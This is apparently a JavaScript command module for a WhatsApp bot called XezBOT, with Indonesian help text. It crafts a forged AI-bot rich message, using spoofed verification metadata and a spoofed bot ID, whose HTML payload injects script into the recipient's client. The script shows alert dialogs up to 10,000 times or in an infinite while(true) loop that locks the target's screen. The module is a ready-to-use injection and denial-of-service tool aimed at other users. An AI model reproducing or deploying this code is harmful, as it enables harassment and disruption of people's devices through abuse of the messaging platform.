'use strict';

const crypto = require('crypto');
const { AIRich } = require('../../lib/MessageBuilder');

/**
 * .alert — FOAHtml Alert Payload Generator
 * 
 * Penggunaan:
 * • .alert                 -> Menampilkan Panduan Alert (Cyber Terminal Format)
 * • .alert Halo Dunia      -> 1x alert('Halo Dunia')
 * • .alert Xez | 5         -> 5x alert('Xez')
 * • .alert -loop           -> Infinite loop: while(true) { alert('XezBOT') }
 * • .alert Pesan Kamu | -loop -> Infinite loop: while(true) { alert('Pesan Kamu') }
 */

const VERIFICATION_METADATA = {
    proofs: [
        {
            version: 1,
            useCase: 1,
            signature: "TklYRUwuTWVzc2FnZUJ1aWxkZXJWNC43LVZlcmlmaWNhdGlvblNpZ25hdHVyZS5NZXRhZGF0YeN55YRyad2+ZA==",
            certificateChain: [
                "TklYRUwuTWVzc2FnZUJ1aWxkZXJWNC43LUNlcnRpZmljYXRlQ2hhaW4uTWV0YWRhdGEOvtJr968bbpKdZreOTwkk9aPN++XPE60RfuzNLkXXc7LE8BOkJOWRpo2oNXaRJ3uCNJ43HY3A+oetnvHSfcxWqmvvTSrBOI5V1NOD6RMsZ/st1XVPUx83AGps1l5jYBOYzqMNy6un2tToJ2Bt9bXRo29tWLZTu8m7TNY/hISwVpVc5tjSet5U7btPN+dMIx2UvykB1jcbWGsdklheeuz8RXSStNXzeaGvsf1lpZ/ugLE4b2BdmlRNKrY6zLE4qFtRYQoS7axOyQX+4QUyN2m9bfm7urQmn+QRSXJwMO7X5kAJJLbkVGJFt9Pm9VXPwQVrK2aaqiXlpusj+7DfDw00OULmYMmZDTqXM0nUVLxj13z0LhMQoQhhNG8utdUn4uKOFceliTZ/xiP+A54GnX9620641bqw3ctfh9NNXPsTEK8hAUD7FDqUhVntHmoEYYEHq8X1tHHZYP49/f2iezTiE8AUaoZo42/jIWQIKohOGNUib2hEqMkW8NsR8vPihvNuqPc0zKZcl6359YFQdjiiW8kCRD/rsDOr9v1eYLFZKYloFyzFqEgj+jcG/V47elOjShJ5CCPwatXwP6HIloVwtgygFsnOFmCg6Ojoivfoz8Nw1qxFwg5OU2cq/1WbWNELKnaFg4eUWCAIJ/3ZIJsEPkgemZxGhE+hdiNn9dkQYBJs1kx2BxdIkJmQ9vJSKkrMz6lTxZM3IJ9mhmKS6zYdU1ppeAao0/ayte997DQParb/AHLN79g0iW1ad0z8ir5jAl0q3a+UZPTSa4YiSqC2PZ/gfxG5wvL2mKmeKowG0RXjmEp5iNxrni+T/HRLZOoH7y0DQ24nMCPg",
                "TklYRUwuTWVzc2FnZUJ1aWxkZXJWNC43LUNlcnRpZmljYXRlQ2hhaW4uTWV0YWRhdGHsL0Ccm0ELINFZ2IaBhKaeWnVuh0o6nZLCioCn9xpSADzwIS5VCWO+1eVXT2atJOyf7FYlpB0/JA3Us+aQtekuIkHu/zBXijORZ4ClF4+sF3cSTNg6gY/+6iwLK/zs3bMg+GeJrcI65vXfs95Shxlb2Rd5GRT2/2yBmR6Zkf5QwMJuptUHWtM26WY7/xlkEKGFYDZVqOSylusiOzSALa815zC6dCiHoJNLBEKMlaZZQOk57/+OYoU5zzTaEgLhyvNFHSyAlyLQ3SGFtVHAaJZHSmmSPyJowCOB+92Gkk6SWVMsk6FbU8QJWFtlhzV/W/gZ7WzUlS/AKgN0th9/cq20ToFkW7X9c+rtYavufmuieqFhXgaMD8AGsoN9QC/HzNC9D1nydPfFYEUr9BHVy2nF5gM58Y59r2rT8p5LPARIkUp8g+5DLhyW0tdZFZ1305o4AHCayZnp5rjcU2Xi/c1Qf/djBGakmijlMs4aMzKJYD0c4Q8jdI7sNyd876K2wRD+L6KeD2QB3PtCS4P7BWAl5gh5CJ6ZBrwcaKXZqcSjEwm52MqVCgYZdapAaNYUy/QndttjLOG0wxxwuX1hIhMjPnIKZR1kwnqD5EqlHpilrnojRZvjVGN4zEKmilS8rNstt4HHs/D849W+Q6LRVWiWMs0cT2IugrX+Skxd8En7Gq52UEmuVBrSTpN+UpIu20NsVb9lsvuYh3XO441606tOEY2eKcZJdTtqrOTNqbbTk0zVn1yhbOCvmfctBNDhTwaC5QMi0P9wjU5XI9SBtkdQLizc5oqpoiHeqgb8+aJHVLcbgIJ/KLZKtRWFDfzRNM02Csx4etUUapVd2NA/L0oMs/O5T9sVj9FBJ7q99GWr3PVmxJb36mHZLXC4k1gGN9swE0LtzYsUdT5tUo9ri/hS3W/SM+F1p4Kh4QIgRcG3ciIHGN44bnDh3HDCz0fDnzKYw0bclMxZPctEyJ5gEOPF6OAkjD9dEaRGq/tEPf1k9Aub+v2dEjnfrYWAm4E5Zfhs2Xh0CT0k+SzhgKd0K/46ChJ20G5+blwpIvahvTVS68+aVIX6CwXs4tcVx6FnmVsMOOkIasfaqQLZYbNBkuLoZnQAq4j8yRekrQ=="
            ]
        }
    ]
};

function getAlertHelpMenu(usedPrefix = '.') {
    return `*[01] Single Alert (Dialog Tunggal)*
├─ *Deskripsi:* Memunculkan 1x popup dialog alert native ke layar target.
├─ *Perintah:* \`${usedPrefix}alert <teks>\`
└─ *Contoh:* \`${usedPrefix}alert Halo dari XezBOT\`

*[02] Counter Loop (Perulangan Kustom)*
├─ *Deskripsi:* Memunculkan dialog alert berurutan sebanyak N kali sesuai angka.
├─ *Perintah:* \`${usedPrefix}alert <teks> | <jumlah>\`
├─ *Contoh 1:* \`${usedPrefix}alert Peringatan Sistem | 5\`
└─ *Contoh 2:* \`${usedPrefix}alert 10 | Security Notice\`

*[03] Infinite Loop (Perulangan Tanpa Batas)*
├─ *Deskripsi:* Mengunci dialog alert secara terus menerus (while-true loop).
├─ *Perintah:* \`${usedPrefix}alert <teks> | -loop\` atau \`${usedPrefix}alert -loop\`
├─ *Contoh 1:* \`${usedPrefix}alert -loop\`
└─ *Contoh 2:* \`${usedPrefix}alert Critical Warning! | -loop\`

*[04] Multi-Baris (Line Breaks Support)*
├─ *Deskripsi:* Mendukung pesan panjang berbaris-baris (enter) & spasi secara utuh.
└─ *Contoh:*
   \`${usedPrefix}alert Baris Pertama\`
   \`Baris Kedua\`
   \`Baris Ketiga | 3\``.trim();
}

function parseAlertInput(text, usedPrefix = '.') {
    let raw = text ? text.slice(usedPrefix.length).trim() : '';
    // Strip command name
    raw = raw.replace(/^[^\s]+\s*/, '');

    // Jika kosong atau help/menu, tandai sebagai permintaan menu bantuan
    if (!raw || raw.trim() === '' || raw.toLowerCase() === 'help' || raw.toLowerCase() === 'menu') {
        return { isHelp: true };
    }

    let isLoop = false;
    if (/(?:^|\s)-{1,2}loop(?:\s|$)/i.test(raw)) {
        isLoop = true;
        raw = raw.replace(/(?:^|\s)-{1,2}loop(?:\s|$)/gi, ' ').trim();
    }

    let alertText = 'XezBOT';
    let count = 1;

    if (raw.includes('|')) {
        const parts = raw.split('|');
        const left = parts[0].trim();
        const right = parts.slice(1).join('|').trim();

        if (/^\d+$/.test(right)) {
            count = parseInt(right, 10);
            alertText = parts[0]; // Jaga newlines dan spasi user
        } else if (/^\d+$/.test(left)) {
            count = parseInt(left, 10);
            alertText = parts.slice(1).join('|'); // Jaga newlines dan spasi user
        } else {
            alertText = raw;
        }
    } else {
        alertText = raw || 'XezBOT';
    }

    if (!alertText || alertText.trim() === '') {
        alertText = 'XezBOT';
    }

    return { alertText, count, isLoop, isHelp: false };
}

function generateAlertScript(alertText, count = 1, isLoop = false) {
    const jsonStr = JSON.stringify(alertText);
    if (isLoop) {
        return `<script>while (true) { alert(${jsonStr}) }</script>`;
    }
    if (count <= 1) {
        return `<script>alert(${jsonStr})</script>`;
    }
    const safeCount = Math.max(1, Math.min(count, 10000));
    return `<script>for (let i=0; i<${safeCount}; i++) { alert(${jsonStr}) }</script>`;
}

async function sendAlertMessage(sock, jid, { alertText = 'XezBOT', count = 1, isLoop = false } = {}) {
    const scriptPayload = generateAlertScript(alertText, count, isLoop);

    const payload = {
        senderKeyDistributionMessage: {
            groupId: "120363411834515372@g.us",
            axolotlSenderKeyDistributionMessage: "Mwib4sDCBxABGiA4qDraSBO0aL4YLoiSyVP0VRZ5pu/Sau6mvJRsIioyiCIhBYAEZj0PIDhKbSO18IMxHV5XJsvJzoV5nhpY77lCzsgi"
        },
        messageContextInfo: {
            deviceListMetadata: {},
            deviceListMetadataVersion: 2,
            botMetadata: {
                messageDisclaimerText: "",
                botResponseId: "b2e40280-433c-45d8-9c1a-270bec558860",
                verificationMetadata: VERIFICATION_METADATA
            }
        },
        botForwardedMessage: {
            message: {
                richResponseMessage: {
                    messageType: 1,
                    submessages: [
                        {
                            messageType: 2,
                            messageText: "XezBOT_Alert"
                        }
                    ],
                    unifiedResponse: {
                        data: Buffer.from(JSON.stringify({
                            "response_id": "4db57b2c-8393-484d-8b9a-8e6d1a14b349",
                            "sections": [
                                {
                                    "view_model": {
                                        "primitive": {
                                            "__typename": "GenAIaeacdsnwHtmlPrimitive",
                                            "payload": scriptPayload,
                                            "trusted_sources": [
                                                "xezz.dev"
                                            ]
                                        },
                                        "__typename": "GenAISingleLayoutViewModel"
                                    }
                                }
                            ]
                        })).toString('base64')
                    },
                    contextInfo: {
                        forwardingScore: 1,
                        isForwarded: true,
                        forwardedAiBotMessageInfo: {
                            botJid: "867051314767696@bot"
                        },
                        forwardOrigin: 4
                    }
                }
            }
        }
    };

    return await sock.relayMessage(jid, payload, {});
}

module.exports = {
    name: 'alert',
    aliases: ['alerts', 'foaalert', 'popalert'],
    description: 'Kirim FOAHtml Alert Box (Mendukung custom text, multiline, counter loop | N, dan -loop infinite)',
    ownerOnly: true,

    async execute({ sock, from, msg, chat, text, usedPrefix = '.', isOwner }) {
        if (!isOwner) return; // Strict Owner Only: jangan mentrigger apapun jika bukan owner

        const targetJid = from || chat || msg?.key?.remoteJid;
        const parsed = parseAlertInput(text, usedPrefix);

        // Jika hanya mengetik .alert (tanpa argumen)
        if (parsed.isHelp) {
            try {
                const rich = new AIRich(sock);
                rich.setTitle('Panduan Alert');
                rich.addText(getAlertHelpMenu(usedPrefix));
                rich.setFooter('XezBOT');
                return await rich.send(targetJid, msg ? { quoted: msg } : {});
            } catch (err) {
                console.error('[ALERT MENU ERROR]', err);
                return await sock.sendMessage(targetJid, {
                    text: `*Panduan Alert*\n\n` + getAlertHelpMenu(usedPrefix)
                }, msg ? { quoted: msg } : {});
            }
        }

        const { alertText, count, isLoop } = parsed;

        try {
            if (msg?.key) {
                await sock.sendMessage(targetJid, { react: { text: '🚨', key: msg.key } }).catch(() => {});
            }
            await sendAlertMessage(sock, targetJid, { alertText, count, isLoop });
            console.log(`[ALERT] Berhasil mengirim alert (${isLoop ? 'INFINITE LOOP' : count + 'x'}) ke ${targetJid}`);
        } catch (err) {
            console.error('[ALERT ERROR]', err);
            if (msg?.reply) {
                await msg.reply(`❌ Gagal mengirim Alert: ${err.message}`);
            } else if (sock?.sendMessage) {
                await sock.sendMessage(targetJid, { text: `❌ Gagal: ${err.message}` }).catch(() => {});
            }
        }
    },

    async run({ sock, m, chat, from, text, usedPrefix = '.', isOwner }) {
        if (!isOwner) return;
        const targetJid = from || chat || m?.key?.remoteJid;
        const parsed = parseAlertInput(text, usedPrefix);

        if (parsed.isHelp) {
            try {
                const rich = new AIRich(sock);
                rich.setTitle('Panduan Alert');
                rich.addText(getAlertHelpMenu(usedPrefix));
                rich.setFooter('XezBOT');
                return await rich.send(targetJid, m ? { quoted: m } : {});
            } catch (err) {
                return await sock.sendMessage(targetJid, {
                    text: `*Panduan Alert*\n\n` + getAlertHelpMenu(usedPrefix)
                }, m ? { quoted: m } : {});
            }
        }

        const { alertText, count, isLoop } = parsed;
        return await sendAlertMessage(sock, targetJid, { alertText, count, isLoop });
    },

    parseAlertInput,
    generateAlertScript,
    sendAlertMessage,
    getAlertHelpMenu
};

